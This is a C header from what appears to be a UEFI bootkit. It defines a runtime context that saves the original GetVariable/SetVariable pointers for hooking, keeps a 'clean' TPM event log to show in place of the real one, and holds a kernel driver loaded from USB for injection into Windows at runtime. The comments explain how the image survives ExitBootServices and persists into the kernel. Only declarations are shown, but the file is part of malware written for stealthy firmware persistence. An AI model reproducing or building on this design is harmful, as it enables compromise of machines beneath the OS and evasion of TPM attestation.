#ifndef RUNTIME_H
#define RUNTIME_H

#include "general.h"

/*
 * Runtime persistence infrastructure.
 *
 * When built as EFI_RUNTIME_DRIVER (subsystem 12), our entire image
 * is allocated in EfiRuntimeServicesCode/Data memory by the firmware.
 * This means all our hooks and data survive ExitBootServices and
 * persist into the Windows kernel runtime.
 *
 * We register a SetVirtualAddressMap notification to convert all
 * pointers from physical to virtual addresses when the OS takes over.
 */

typedef struct {
    /* Original function pointers (need VA conversion) */
    VOID                    *OrigGetVariable;
    VOID                    *OrigSetVariable;

    /* Runtime services pointer (need VA conversion) */
    EFI_RUNTIME_SERVICES    *RT;

    /* Clean TPM event log (allocated as EfiRuntimeServicesData) */
    VOID                    *CleanLogBuf;
    UINTN                    CleanLogSize;
    EFI_PHYSICAL_ADDRESS     CleanLogPhys;

    /* Embedded kernel driver (loaded from USB during boot services) */
    VOID                    *DriverImage;
    UINTN                    DriverImageSize;

    /* State flags */
    BOOLEAN                  BootServicesActive;
    BOOLEAN                  VaMapDone;
    BOOLEAN                  DriverInjected;
} RT_CONTEXT;

extern RT_CONTEXT gRtCtx;

void RuntimeInit(void);
void RuntimeRegisterVaMapNotify(void);
EFI_STATUS RuntimeLoadDriverFromDisk(EFI_HANDLE ImageHandle);

/* Called by SetVirtualAddressMap notification — converts all pointers */
void EFIAPI RuntimeVaMapNotify(EFI_EVENT Event, VOID *Context);

#endif
